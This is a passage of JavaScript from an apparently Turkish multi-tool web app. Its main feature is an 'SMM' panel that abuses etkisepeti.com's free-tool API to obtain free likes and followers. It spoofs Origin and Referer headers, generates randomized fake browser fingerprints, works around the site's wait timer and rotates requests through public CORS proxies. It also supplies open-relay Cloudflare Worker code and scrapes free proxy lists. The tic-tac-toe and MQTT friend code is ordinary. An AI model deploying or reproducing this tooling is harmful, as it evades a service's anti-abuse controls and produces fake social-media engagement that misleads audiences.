  const plat = navigator.platform || 'iPhone';
  const seed = `${sw}-${sh}-${cores}-${tz}-${Date.now()}-${Math.random()}`;
  const hash = str => {
    let h = 0;
    for (let i = 0; i < str.length; i++) h = ((h << 5) - h) + str.charCodeAt(i) | 0;
    return 'fp_' + Math.abs(h).toString(16) + str.length.toString(16);
  };
  return {
    canvas_fp: hash('c_' + seed),
    screen_res: `${sw}x${sh}`,
    viewport_res: `${vw}x${vh}`,
    pixel_ratio: String(window.devicePixelRatio || 1),
    touch_points: navigator.maxTouchPoints || 0,
    cores: String(cores),
    platform: plat,
    timezone: tz,
    language: lang,
    audio_fp: hash('a_' + seed + cores),
    webgl_fp: hash('w_' + seed + sw)
  };
}

function openSMM(){
  state.currentService = 'smm';
  const panel = $('servicePanel');
  const proxyVal = localStorage.getItem('hst_smm_proxy') || '';
  panel.innerHTML = `
    <div class="service-title">🚀 Hapsolmusum SMM</div>
    <div class="service-desc">78 servis, 11 kategori. Miktar: 100 (sabit). CORS engeli olursa aşağıdaki proxy ayarını kullan.</div>
    <details style="margin-bottom:12px;background:rgba(255,255,255,.03);padding:10px;border-radius:10px;border:1px solid var(--glass-border);">
      <summary style="cursor:pointer;font-weight:700;color:#ffb3b8;">⚙ Gelişmiş: CORS Proxy Ayarları (SMM için)</summary>
      <div class="service-form" style="margin-top:10px;">
        <input type="url" id="smmProxyInput" placeholder="https://senin-worker.workers.dev/?target=" value="${esc(proxyVal)}">
        <button type="button" id="saveSmmProxy">KAYDET</button>
        <button type="button" id="copyWorkerCode">WORKER KODUNU KOPYALA</button>
      </div>
      <div style="font-size:12px;color:var(--text-muted);line-height:1.5;">
        Cloudflare Workers ücretsiz hesap açıp aşağıdaki kodu yapıştır, çıkan URL'yi yukarıya yaz.
      </div>
    </details>
    <button type="button" id="quickProxyFetch" class="btn-secondary" style="margin-bottom:12px;padding:10px;">
      ⚡ Hızlı Proxy Çek (GitHub)
    </button>
    <div class="grid-cards" id="smmCats"></div>
    <div id="smmList" style="margin-bottom:12px;"></div>
    <div id="smmOrderBox"></div>
    <div class="service-output" id="svcOutput">> Bir kategori ve servis seç...</div>
  `;
  $('saveSmmProxy').onclick = () => {
    const v = $('smmProxyInput').value.trim();
    localStorage.setItem('hst_smm_proxy', v);
    toast('SMM proxy kaydedildi');
  };
  $('copyWorkerCode').onclick = () => {
    const worker = `export default {
  async fetch(request) {
    const u = new URL(request.url);
    const target = u.searchParams.get('target');
    if (!target) return new Response('target yok', { status: 400 });
    const init = {
      method: request.method,
      headers: request.headers,
      body: ['GET','HEAD'].includes(request.method) ? undefined : await request.text()
    };
    const r = await fetch(target, init);
    const h = new Headers(r.headers);
    h.set('Access-Control-Allow-Origin', '*');
    h.set('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
    h.set('Access-Control-Allow-Headers', '*');
    return new Response(r.body, { status: r.status, headers: h });
  }
};`;
    if (navigator.clipboard) navigator.clipboard.writeText(worker).then(() => toast('Worker kodu kopyalandı!'));
  };
  $('quickProxyFetch').onclick = async () => {
    const btn = $('quickProxyFetch');
    btn.disabled = true; btn.textContent = 'Çekiliyor...';
    try {
      const sources = [
        'https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/http.txt',
        'https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/socks4.txt',
        'https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/socks5.txt',
        'https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt',
        'https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt'
      ];
      let all = [];
      const results = await Promise.allSettled(sources.map(async u => {
        const r = await fetchTimeout(u, {}, 12000);
        if (!r.ok) throw new Error('HTTP ' + r.status);
        const t = await r.text();
        return t.split('\n').map(x => x.trim()).filter(x => x && !x.startsWith('#') && /^[^:\s]+:\d{2,5}$/.test(x));
      }));
      results.forEach(r => { if (r.status === 'fulfilled') all.push(...r.value); });
      const unique = [...new Set(all)];
      DB.setProxies(unique);
      toast(unique.length + ' proxy çekildi');
    } catch (e) {
      toast('Proxy çekilemedi: ' + e.message);
    }
    btn.disabled = false;
    btn.textContent = '⚡ Hızlı Proxy Çek (GitHub)';
  };
  renderSMMCats();
}

function renderSMMCats(){
  const wrap = $('smmCats');
  if (!wrap) return;
  wrap.innerHTML = '';
  Object.entries(SMM_CATEGORIES).forEach(([k, cat]) => {
    const d = document.createElement('div');
    d.className = 'cat-card' + (state.smm.category === k ? ' active' : '');
    d.textContent = `${cat.ad} (${cat.keys.length})`;
    d.onclick = () => {
      state.smm.category = k;
      state.smm.selected = null;
      renderSMMCats();
    };
    wrap.appendChild(d);
  });
  renderSMMServices();
}

function renderSMMServices(){
  const wrap = $('smmList');
  const orderBox = $('smmOrderBox');
  if (!wrap) return;
  orderBox.innerHTML = '';
  const cat = SMM_CATEGORIES[state.smm.category];
  wrap.innerHTML = `<div style="font-weight:700;margin-bottom:6px;color:#ff8a92;">${cat.ad} Servisleri:</div>`;
  cat.keys.forEach(k => {
    const s = SMM_SERVICES[k];
    if (!s) return;
    const item = document.createElement('div');
    item.className = 'svc-item';
    item.innerHTML = `<span>[${k}] ${esc(s.name)}</span><span style="color:#ff8a92;">SEÇ</span>`;
    item.onclick = () => selectSMMService(k);
    wrap.appendChild(item);
  });
}

function selectSMMService(k){
  const s = SMM_SERVICES[k];
  state.smm.selected = { key: k, ...s };
  const box = $('smmOrderBox');
  box.innerHTML = `
    <div style="background:rgba(227,10,23,.12);border:1px solid rgba(227,10,23,.4);padding:14px;border-radius:12px;margin-bottom:12px;">
      <div style="font-weight:700;margin-bottom:8px;">Seçilen: ${esc(s.name)} — Miktar: 100</div>
      <form class="service-form" id="smmForm">
        <input type="url" id="smmUrl" placeholder="${esc(s.example)}" required>
        <button type="submit" id="smmSendBtn">GÖNDER</button>
      </form>
    </div>
  `;
  $('smmForm').addEventListener('submit', async e => {
    e.preventDefault();
    const url = $('smmUrl').value.trim();
    if (!/^https?:\/\//i.test(url)) return alert('Geçerli bir http(s) linki gir!');
    await runSMMRequest(state.smm.selected.id, url);
  });
}

async function smmPost(targetUrl, bodyObj){
  const bodyStr = JSON.stringify(bodyObj);
  const headers = {
    'Content-Type': 'application/json',
    'Accept': 'application/json, text/plain, */*',
    'Origin': 'https://etkisepeti.com',
    'Referer': 'https://etkisepeti.com/'
  };
  const attempts = [];
  const customProxy = (localStorage.getItem('hst_smm_proxy') || '').trim();
  if (customProxy){
    if (customProxy.includes('{url}')){
      attempts.push({ name: 'custom-worker', url: customProxy.replace('{url}', encodeURIComponent(targetUrl)) });
    } else if (customProxy.includes('target=')){
      attempts.push({ name: 'custom-worker', url: customProxy + encodeURIComponent(targetUrl) });
    } else {
      const sep = customProxy.includes('?') ? '&' : '?';
      attempts.push({ name: 'custom-worker', url: customProxy + sep + 'target=' + encodeURIComponent(targetUrl) });
    }
  }
  attempts.push({ name: 'direct', url: targetUrl });
  attempts.push({ name: 'corsproxy.io', url: 'https://corsproxy.io/?url=' + encodeURIComponent(targetUrl) });
  attempts.push({ name: 'codetabs', url: 'https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(targetUrl) });
  attempts.push({ name: 'cors.eu.org', url: 'https://cors.eu.org/' + targetUrl });
  attempts.push({ name: 'thingproxy', url: 'https://thingproxy.freeboard.io/fetch/' + targetUrl });
  attempts.push({ name: 'cors.lol', url: 'https://api.cors.lol/?url=' + encodeURIComponent(targetUrl) });
  attempts.push({ name: 'allorigins', url: 'https://api.allorigins.win/raw?url=' + encodeURIComponent(targetUrl) });

  const errors = [];
  for (const at of attempts){
    try {
      const res = await fetchTimeout(at.url, {
        method: 'POST',
        headers,
        body: bodyStr
      }, 15000);
      const text = await res.text();
      let data = null;
      try { data = JSON.parse(text); } catch {}
      if (data !== null){
        return { ok: res.ok, status: res.status, data, raw: text, via: at.name };
      }
      if (res.status >= 200 && res.status < 500){
        return { ok: res.ok, status: res.status, data: null, raw: text.slice(0, 1000), via: at.name };
      }
      errors.push(`${at.name}: HTTP ${res.status}`);
    } catch (e){
      errors.push(`${at.name}: ${e.message}`);
    }
  }
  throw new Error('Tüm CORS denemeleri başarısız. (' + errors.join(' | ') + '). SMM panelindeki gelişmiş ayardan Cloudflare Worker proxy kur.');
}

async function runSMMRequest(svcId, targetUrl){
  const outEl = $('svcOutput');
  outEl.innerHTML = '';
  const fp = buildFP();
  const trace = 'ts_' + Math.random().toString(36).slice(2, 10);
  const quantity = 100;

  log('info', `[1/5] Session oluşturuluyor: ${trace}...`);
  log('dim', `[2/5] FP: ${fp.canvas_fp} | Ekran: ${fp.screen_res} | Çekirdek: ${fp.cores}`);
  log('info', '[3/5] wait_token isteniyor...');

  try {
    const waitRes = await smmPost('https://api.etkisepeti.com/v1/free-tool/waiting-session', {
      free_tool_id: svcId,
      target_url: targetUrl,
      quantity
    });
    log('dim', `Yanıt kaynağı: ${waitRes.via} | HTTP ${waitRes.status}`);
    const d = waitRes.data;
    if (!d){
      log('err', '✗ API yanıtı JSON değil: ' + (waitRes.raw || 'Boş'));
      return;
    }
    const l1 = (d && typeof d === 'object' && d.data) ? d.data : d;
    const l2 = (l1 && typeof l1 === 'object' && l1.data) ? l1.data : l1;
    const waitToken = l2?.wait_token || d.wait_token || l1?.wait_token;

    if (!waitToken){
      log('warn', '⚠ wait_token alınamadı. API yanıtı: ' + JSON.stringify(d).slice(0, 300));
      log('info', 'Bu hata Cloudflare/CORS engelinden olur. SMM panelindeki ⚙ Gelişmiş ayardan Cloudflare Worker proxy kurup adresini kaydet.');
      return;
    }
    const waitSeconds = Number(l2.wait_seconds || 60);
    log('ok', `✓ wait_token alındı: ${String(waitToken).slice(0, 10)}...`);
    log('info', `[4/5] Sayaç: ${waitSeconds} saniye...`);

    let pings = 0;
    const pingTimer = setInterval(() => {
      fetch('https://etkisepeti.com/', { mode: 'no-cors', cache: 'no-store' }).catch(() => {});
      pings++;
    }, 10000);

    await new Promise(resolve => {
      const start = Date.now();
      let prog = document.createElement('div');
      prog.className = 'progress-box';
      prog.innerHTML = `<div id="smmProgText"></div><div class="progress-bar"><div class="progress-fill" id="smmProgFill"></div></div>`;
      outEl.appendChild(prog);
      const timer = setInterval(() => {
        const elapsed = Math.floor((Date.now() - start) / 1000);
        const rem = Math.max(0, waitSeconds - elapsed);
        const pct = Math.min(100, Math.round((elapsed / waitSeconds) * 100));
        const txt = $('smmProgText'), fill = $('smmProgFill');
        if (txt) txt.textContent = `Kalan: ${rem}s | Ping: ${pings}`;
        if (fill) fill.style.width = pct + '%';
        if (elapsed >= waitSeconds){
          clearInterval(timer);
          clearInterval(pingTimer);
          resolve();
        }
      }, 1000);
    });

    log('ok', `✓ Sayaç tamamlandı (${pings} ping).`);
    log('info', '[5/5] Ana istek gönderiliyor...');

    const finalRes = await smmPost('https://api.etkisepeti.com/v1/free-tool/request', {
      free_tool_id: svcId,
      target_url: targetUrl,
      quantity,
      identifiers: fp,
      wait_token: waitToken
    });
    log('ok', '══════════════════════════');
    log('ok', 'Kaynak: ' + finalRes.via + ' | HTTP ' + finalRes.status);
    log('ok', JSON.stringify(finalRes.data || finalRes.raw, null, 2));
    log('ok', '══════════════════════════');
    HistoryDB.add({ type: 'SMM', detail: svcId + ' → ' + targetUrl });
  } catch (err){
    log('err', '✗ SMM Hatası: ' + err.message);
  }
}

/* ============================================================
   MQTT + ARKADAŞ + OYUN (orijinal — değişmedi)
   ============================================================ */
function initMQTT(){
  if (typeof mqtt === 'undefined') return;
  try {
    const client = mqtt.connect('wss://broker.emqx.io:8084/mqtt', {
      clientId: 'hst_' + Math.random().toString(16).slice(2, 10),
      reconnectPeriod: 3000,
      connectTimeout: 10000
    });
    state.mqtt = client;
    client.on('connect', () => {
      subscribePersonalTopic();
      if (state.game.topic) client.subscribe(state.game.topic);
    });
    client.on('message', (topic, payload) => {
      let msg;
      try { msg = JSON.parse(payload.toString()); } catch { return; }
      handleMQTTMessage(topic, msg);
    });
  } catch {}
}
function personalTopic(code){ return 'hst_v5/user/' + safeTopicCode(code); }
function subscribePersonalTopic(){
  if (!state.mqtt || !state.user) return;
  state.mqtt.subscribe(personalTopic(state.user.friendCode));
}
function saveSocial(){
  if (!state.user) return;
  DB.saveSocial(state.user.email, { friends: state.friends, requests: state.requests });
}
function handleMQTTMessage(topic, msg){
  if (topic.startsWith('hst_v5/cam/')) { handleCamMessage(topic, msg); return; }
  if (topic === personalTopic(state.user.friendCode)){
    if (msg.type === 'friend_request'){
      if (!state.requests.find(r => r.code === msg.from.code)){
        state.requests.push(msg.from);
        saveSocial();
        toast(`👥 Arkadaşlık isteği: ${msg.from.username}`);
        if (state.currentService === 'friends') openFriends();
      }
    } else if (msg.type === 'friend_accept'){
      if (!state.friends.find(f => f.code === msg.from.code)){
        state.friends.push({ ...msg.from, online: true });
        saveSocial();
        toast(`✅ ${msg.from.username} arkadaşlık isteğini kabul etti`);
        if (state.currentService === 'friends') openFriends();
      }
    } else if (msg.type === 'game_invite'){
      if (confirm(`🎮 ${msg.from.username} seni XOX oyununa davet ediyor!\nOda: ${msg.room}\nKatılmak istiyor musun?`)){
        openService('games');
        setTimeout(() => joinOnlineRoom(msg.room, msg.from.username), 150);
      }
    }
  } else if (topic.startsWith('hst_v5/xox/room/')){
    handleRoomMessage(topic, msg);
  } else if (topic === 'hst_v5/xox/lobby'){
    if (msg.type === 'search' && msg.code !== state.user.friendCode){
      if (state.game.searching && !state.game.room){
        if (state.user.friendCode > msg.code){
          state.mqtt.unsubscribe('hst_v5/xox/lobby');
          clearTimeout(state.game.searchTimer);
          state.game.searching = false;
          joinOnlineRoom(msg.room, msg.username);
        }
      }
    }
  }
}

function openFriends(){
  state.currentService = 'friends';
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">👥 Arkadaşlar & Davet</div>
    <div class="service-desc">Arkadaş kodun: <strong>${esc(state.user.friendCode)}</strong> — bu kodu paylaş veya arkadaşının kodunu gir.</div>
    <form class="service-form" id="addFriendForm">
      <input type="text" id="friendCodeInput" placeholder="Arkadaş Kodu (örn: ruzgar#1234)" required>
      <button type="submit">İSTEK GÖNDER</button>
    </form>
    <div style="margin-top:14px;">
      <div style="font-weight:700;margin-bottom:8px;color:#fbbf24;">📩 Gelen İstekler (${state.requests.length})</div>
      <div id="reqList"></div>
    </div>
    <div style="margin-top:16px;">
      <div style="font-weight:700;margin-bottom:8px;color:#4ade80;">🤝 Arkadaşlarım (${state.friends.length})</div>
      <div id="friendsList"></div>
    </div>
    <div class="service-output" id="svcOutput" style="margin-top:12px;">> MQTT durumu: ${state.mqtt?.connected ? 'Bağlı' : 'Bağlanıyor...'}</div>
  `;
  $('addFriendForm').addEventListener('submit', e => {
    e.preventDefault();
    const code = $('friendCodeInput').value.trim();
    if (!code || !code.includes('#')) return alert('Kod örn: kullanici#1234 şeklinde olmalı');
    if (code === state.user.friendCode) return alert('Kendi kodunu ekleyemezsin');
    const username = code.split('#')[0];
    if (state.mqtt){
      state.mqtt.publish(personalTopic(code), JSON.stringify({
        type: 'friend_request',
        from: { username: state.user.username, code: state.user.friendCode }
      }));
      toast('Arkadaşlık isteği gönderildi');
    }
    if (!state.friends.find(f => f.code === code)){
      state.friends.push({ username, code, online: true, pending: true });
      saveSocial();
      openFriends();
    }
  });
  renderFriendLists();
}
function renderFriendLists(){
  const reqList = $('reqList'), fl = $('friendsList');
  if (reqList){
    reqList.innerHTML = state.requests.length ? '' : '<div style="color:#888;font-size:13px;">İstek yok.</div>';
    state.requests.forEach((r, idx) => {
      const div = document.createElement('div');
      div.className = 'friend-row';
      div.innerHTML = `<div>${esc(r.username)} <span style="color:#888;">(${esc(r.code)})</span></div>
        <div>
          <button class="game-tab active" data-acc="${idx}">Kabul Et</button>
          <button class="game-tab" data-rej="${idx}">Reddet</button>
        </div>`;
      div.querySelector('[data-acc]').onclick = () => {
        if (!state.friends.find(f => f.code === r.code)) state.friends.push({ ...r, online: true });
        state.requests.splice(idx, 1);
        saveSocial();
        if (state.mqtt){
          state.mqtt.publish(personalTopic(r.code), JSON.stringify({
            type: 'friend_accept',
            from: { username: state.user.username, code: state.user.friendCode }
          }));
        }
        openFriends();
      };
      div.querySelector('[data-rej]').onclick = () => {
        state.requests.splice(idx, 1);
        saveSocial();
        openFriends();
      };
      reqList.appendChild(div);
    });
  }
  if (fl){
    fl.innerHTML = state.friends.length ? '' : '<div style="color:#888;font-size:13px;">Henüz arkadaş yok.</div>';
    state.friends.forEach(f => {
      const div = document.createElement('div');
      div.className = 'friend-row';
      div.innerHTML = `<div><span class="status-dot"></span>${esc(f.username)} <span style="color:#888;">(${esc(f.code)})</span></div>
        <button class="game-tab active" data-inv="${esc(f.code)}">🎮 XOX Davet</button>`;
      div.querySelector('button').onclick = () => inviteFriendToXOX(f.code, f.username);
      fl.appendChild(div);
    });
  }
}
function inviteFriendToXOX(code, name){
  const room = 'XOX-' + Math.floor(1000 + Math.random() * 9000);
  openService('games');
  setTimeout(() => {
    createOnlineRoom(room, true);
    if (state.mqtt){
      state.mqtt.publish(personalTopic(code), JSON.stringify({
        type: 'game_invite',
        from: { username: state.user.username, code: state.user.friendCode },
        room
      }));
    }
    toast(`${name} adlı arkadaşına ${room} daveti gönderildi`);
  }, 100);
}

function openGames(){
  state.currentService = 'games';
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">🎮 Oyun Alanı — XOX Arena</div>
    <div class="service-desc">Bota karşı oyna, rakip bul veya oda koduyla arkadaşını davet et.</div>
    <div class="game-tabs">
      <button class="game-tab active" id="tabAi">🤖 Tek Oyna (Bot)</button>
      <button class="game-tab" id="tabFind">🔍 Rakip Bul (Online)</button>
      <button class="game-tab" id="tabRoom">🔑 Oda Kur / Katıl</button>
    </div>
    <div id="gameControls"></div>
    <div class="game-status" id="gameStatus">Bir mod seç.</div>
    <div class="xox-board" id="xoxBoard"></div>
    <div class="service-output" id="svcOutput">> XOX hazır...</div>
  `;
  $('tabAi').onclick = () => setupAi();
  $('tabFind').onclick = () => setupFind();
  $('tabRoom').onclick = () => setupRoom();
  setupAi();
}
function setActiveTab(id){
  document.querySelectorAll('.game-tab').forEach(b => b.classList.remove('active'));
  const el = $(id); if (el) el.classList.add('active');
}
function resetBoard(mode){
  state.game.mode = mode;
  state.game.board = Array(9).fill('');
  state.game.turn = 'X';
  state.game.active = mode === 'ai';
  state.game.myMark = 'X';
  state.game.room = null;
  state.game.opponent = null;
  state.game.searching = false;
  clearTimeout(state.game.searchTimer);
  if (state.mqtt && state.game.topic){
    state.mqtt.unsubscribe(state.game.topic);
    state.game.topic = null;
  }
}
function setupAi(){
  setActiveTab('tabAi');
  resetBoard('ai');
  $('gameControls').innerHTML = `
    <div class="service-form">
      <select id="aiDiff">
        <option value="easy">Kolay Bot</option>
        <option value="medium">Orta Bot</option>
        <option value="hard" selected>Zor Bot (Yenilmez)</option>
      </select>
      <button id="restartAi" type="button">YENİDEN BAŞLAT</button>
    </div>`;
  $('aiDiff').value = state.game.difficulty;
  $('aiDiff').onchange = e => { state.game.difficulty = e.target.value; };
  $('restartAi').onclick = setupAi;
  renderBoard();
  $('gameStatus').textContent = 'Sıra sende (X)';
}
function setupFind(){
  setActiveTab('tabFind');
  resetBoard('online');
  $('gameControls').innerHTML = `
    <div class="service-form">
      <input type="text" id="nickInput" value="${esc(state.user.username)}" placeholder="Takma ad">
      <button id="findMatchBtn" type="button">🔍 RAKİP BUL</button>
      <button id="cancelMatchBtn" type="button">İPTAL</button>
    </div>`;
  $('gameStatus').textContent = 'Rakip Bul butonuna bas.';
  renderBoard();
  $('findMatchBtn').onclick = startMatchmaking;
  $('cancelMatchBtn').onclick = () => {
    if (state.mqtt) state.mqtt.unsubscribe('hst_v5/xox/lobby');
    clearTimeout(state.game.searchTimer);
    state.game.searching = false;
    $('gameStatus').textContent = 'Eşleşme iptal edildi.';
  };
}
function setupRoom(){
  setActiveTab('tabRoom');
  resetBoard('online');
  $('gameControls').innerHTML = `
    <div class="service-form">
      <button id="createRoomBtn" type="button">➕ Oda Oluştur</button>
      <input type="text" id="joinRoomInput" placeholder="Oda Kodu (örn: XOX-1234)">
      <button id="joinRoomBtn" type="button">🚪 Katıl</button>
    </div>`;
  $('gameStatus').textContent = 'Oda oluştur veya kodla katıl.';
  renderBoard();
  $('createRoomBtn').onclick = () => {
    const room = 'XOX-' + Math.floor(1000 + Math.random() * 9000);
    createOnlineRoom(room, true);
  };
  $('joinRoomBtn').onclick = () => {
    const room = $('joinRoomInput').value.trim().toUpperCase();
    if (!room) return;
    joinOnlineRoom(room, 'Rakip');
  };
}
function startMatchmaking(){
  if (!state.mqtt || !state.mqtt.connected) return alert('MQTT bağlanıyor, biraz bekle.');
  state.game.searching = true;
  state.mqtt.subscribe('hst_v5/xox/lobby');
  const proposedRoom = 'XOX-' + Math.floor(1000 + Math.random() * 9000);
  state.game.room = proposedRoom;
  state.game.myMark = 'X';
  state.mqtt.publish('hst_v5/xox/lobby', JSON.stringify({
    type: 'search',
    room: proposedRoom,
    username: $('nickInput').value.trim() || state.user.username,
    code: state.user.friendCode
  }));
  $('gameStatus').textContent = '🔍 Rakip aranıyor... (20s)';
  state.game.searchTimer = setTimeout(() => {
    if (state.game.searching){
      state.game.searching = false;
      state.mqtt.unsubscribe('hst_v5/xox/lobby');
      $('gameStatus').textContent = 'Rakip bulunamadı. Tekrar dene veya oda kur.';
    }
  }, 20000);
}
function createOnlineRoom(room, isHost){
  if (!state.mqtt) return alert('MQTT yok!');
  state.game.mode = 'online';
  state.game.room = room;
  state.game.myMark = 'X';
  state.game.turn = 'X';
  state.game.board = Array(9).fill('');
  state.game.active = false;
  state.game.isHost = !!isHost;
  state.game.topic = 'hst_v5/xox/room/' + safeTopicCode(room);
  state.mqtt.subscribe(state.game.topic);
  $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(room)} — Sen X'sin. Rakip bekleniyor...</div>`;
  renderBoard();
  log('ok', 'Oda oluşturuldu: ' + room);
}
function joinOnlineRoom(room, opponentName){
  if (!state.mqtt) return alert('MQTT yok!');
  state.game.mode = 'online';
  state.game.room = room;
  state.game.myMark = 'O';
  state.game.turn = 'X';
  state.game.board = Array(9).fill('');
  state.game.active = true;
  state.game.opponent = opponentName;
  state.game.isHost = false;
  state.game.topic = 'hst_v5/xox/room/' + safeTopicCode(room);
  state.mqtt.subscribe(state.game.topic);
  state.mqtt.publish(state.game.topic, JSON.stringify({
    type: 'join',
    code: state.user.friendCode,
    username: state.user.username
  }));
  $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(room)} — Sen O'sun. Rakip (X) başlar.</div>`;
  renderBoard();
  log('ok', `${room} odasına katıldın (O)`);
}
function handleRoomMessage(topic, msg){
  if (!state.game.room) return;
  const expected = 'hst_v5/xox/room/' + safeTopicCode(state.game.room);
  if (topic !== expected) return;
  if (msg.code === state.user.friendCode && msg.type !== 'restart_req') return;

  if (msg.type === 'join' && state.game.isHost){
    state.game.opponent = msg.username || 'Rakip';
    state.game.active = true;
    state.game.turn = 'X';
    $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(state.game.room)} — Rakip: ${esc(state.game.opponent)}. Sıra: X</div>`;
    log('ok', `${state.game.opponent} katıldı!`);
    state.mqtt.publish(expected, JSON.stringify({
      type: 'sync',
      board: state.game.board,
      turn: state.game.turn,
      code: state.user.friendCode,
      xName: state.user.username,
      oName: msg.username
    }));
  } else if (msg.type === 'sync' && !state.game.isHost){
    state.game.board = msg.board || Array(9).fill('');
    state.game.turn = msg.turn || 'X';
    state.game.active = true;
    state.game.opponent = msg.xName || state.game.opponent;
    renderBoard();
    $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(state.game.room)} — Rakip: ${esc(state.game.opponent)}. Sıra: ${state.game.turn}</div>`;
  } else if (msg.type === 'move'){
    if (state.game.board[msg.idx] === ''){
      state.game.board[msg.idx] = msg.mark;
      state.game.turn = msg.mark === 'X' ? 'O' : 'X';
      renderBoard();
      checkWinner(msg.mark);
    }
  } else if (msg.type === 'restart'){
    state.game.board = Array(9).fill('');
    state.game.turn = 'X';
    state.game.active = true;
    renderBoard();
    $('gameStatus').textContent = 'Yeni oyun başladı! Sıra: X';
  } else if (msg.type === 'restart_req' && state.game.isHost){
    state.mqtt.publish(expected, JSON.stringify({ type: 'restart', code: state.user.friendCode }));
  }
}
function renderBoard(){
  const boardEl = $('xoxBoard');
  if (!boardEl) return;
  boardEl.innerHTML = '';
  state.game.board.forEach((val, idx) => {
    const cell = document.createElement('div');
    cell.className = 'xox-cell' + (val === 'X' ? ' x' : val === 'O' ? ' o' : '');
    cell.textContent = val;
    cell.onclick = () => onCellClick(idx);
    boardEl.appendChild(cell);
  });
}
function onCellClick(idx){
  if (!state.game.active) return;
  if (state.game.board[idx] !== '') return;

  if (state.game.mode === 'ai'){
    if (state.game.turn !== 'X') return;
    makeMove(idx, 'X');
    if (state.game.active) setTimeout(botMove, 280);
  } else {
    if (!state.game.room) return toast('Önce oda oluştur veya rakiple eşleş!');
    if (state.game.turn !== state.game.myMark) return toast('Sıra rakipte!');
    makeMove(idx, state.game.myMark);
    if (state.mqtt && state.game.topic){
      state.mqtt.publish(state.game.topic, JSON.stringify({
        type: 'move',
        idx,
        mark: state.game.myMark,
        code: state.user.friendCode
      }));
    }
  }
}
function makeMove(idx, mark){
  state.game.board[idx] = mark;
  state.game.turn = mark === 'X' ? 'O' : 'X';
  renderBoard();
  checkWinner(mark);
}
const WIN_LINES = [[0,1,2],[3,4,5],[6,7,8],[0,3,6],[1,4,7],[2,5,8],[0,4,8],[2,4,6]];
function checkWinner(mark){
  const b = state.game.board;
  for (const line of WIN_LINES){
    if (b[line[0]] && b[line[0]] === b[line[1]] && b[line[1]] === b[line[2]]){
      state.game.active = false;
      const cells = document.querySelectorAll('.xox-cell');
      line.forEach(i => cells[i]?.classList.add('win'));
      const myWin = mark === state.game.myMark;
      const msg = myWin ? '🏆 KAZANDIN!' : `❌ ${mark} Kazandı!`;
      $('gameStatus').textContent = msg;
      log('ok', msg);
      return;
    }
  }
  if (!b.includes('')){
    state.game.active = false;
    $('gameStatus').textContent = '🤝 BERABERE!';
    log('warn', 'Oyun berabere bitti.');
  }
}
function botMove(){
  const b = state.game.board;
  const empty = b.map((v, i) => v === '' ? i : null).filter(v => v !== null);
  if (!empty.length || !state.game.active) return;
  let pick;
  if (state.game.difficulty === 'easy'){
    pick = empty[Math.floor(Math.random() * empty.length)];
  } else if (state.game.difficulty === 'medium'){
    pick = findBest(b, 'O') ?? findBest(b, 'X') ?? empty[0];
  } else {
    pick = minimaxRoot(b.slice(), 'O');
  }
  makeMove(pick, 'O');
}
function findBest(board, player){
  for (const l of WIN_LINES){
    const vals = [board[l[0]], board[l[1]], board[l[2]]];
    if (vals.filter(v => v === player).length === 2 && vals.includes('')){
      return l[vals.indexOf('')];
    }
  }
  return null;
}
function minimaxRoot(newBoard, player){
  let bestScore = -Infinity, bestMove = 0;
  for (let i = 0; i < 9; i++){
    if (newBoard[i] === ''){
      newBoard[i] = player;
      const score = minimax(newBoard, 0, false);
      newBoard[i] = '';
      if (score > bestScore){ bestScore = score; bestMove = i; }
    }
  }
  return bestMove;
}
function minimax(board, depth, isMax){
  const w = getWinner(board);
  if (w === 'O') return 10 - depth;
  if (w === 'X') return depth - 10;
  if (!board.includes('')) return 0;
  if (isMax){
    let best = -Infinity;
    for (let i = 0; i < 9; i++){
      if (board[i] === ''){
        board[i] = 'O';
        best = Math.max(best, minimax(board, depth + 1, false));
        board[i] = '';
      }
    }
    return best;
  } else {
    let best = Infinity;
    for (let i = 0; i < 9; i++){
      if (board[i] === ''){
        board[i] = 'X';
        best = Math.min(best, minimax(board, depth + 1, true));
        board[i] = '';
      }
    }
    return best;
  }
}
function getWinner(b){
  for (const l of WIN_LINES){
    if (b[l[0]] && b[l[0]] === b[l[1]] && b[l[1]] === b[l[2]]) return b[l[0]];
  }
  return null;
}

/* ============================================================
   OSINT (orijinal — değişmedi)
   ============================================================ */
async function svcProxyFetch(){
  log('info', '> GitHub kaynaklarından proxy çekiliyor...');
  const sources = [
    'https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/http.txt',
    'https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/socks4.txt',
    'https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/socks5.txt',
    'https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt',
    'https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt'
  ];
  const all = [];
  const results = await Promise.allSettled(sources.map(async (u, i) => {
    const res = await fetchTimeout(u, {}, 12000);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const text = await res.text();
    const lines = text.split('\n').map(x => x.trim()).filter(x => x && !x.startsWith('#') && /^[^:\s]+:\d{2,5}$/.test(x));
    return { i, lines };
  }));
  results.forEach(r => {
    if (r.status === 'fulfilled'){
      all.push(...r.value.lines);
      log('ok', `✓ Kaynak ${r.value.i + 1}: ${r.value.lines.length} proxy`);
    } else {
      log('err', `✗ Kaynak: ${r.reason.message}`);
    }
  });
  const unique = [...new Set(all)];
  DB.setProxies(unique);
  log('ok', '════════════════════');
  log('ok', `TOPLAM: ${unique.length} proxy kaydedildi`);
  unique.slice(0, 20).forEach((p, i) => log('dim', `${i + 1}. ${p}`));
  const blob = new Blob([unique.join('\n')], { type: 'text/plain' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url; a.download = 'proxies.txt'; a.textContent = '[proxies.txt İndir]';
  a.style.cssText = 'color:#4ade80;text-decoration:underline;cursor:pointer;display:inline-block;margin-top:6px';
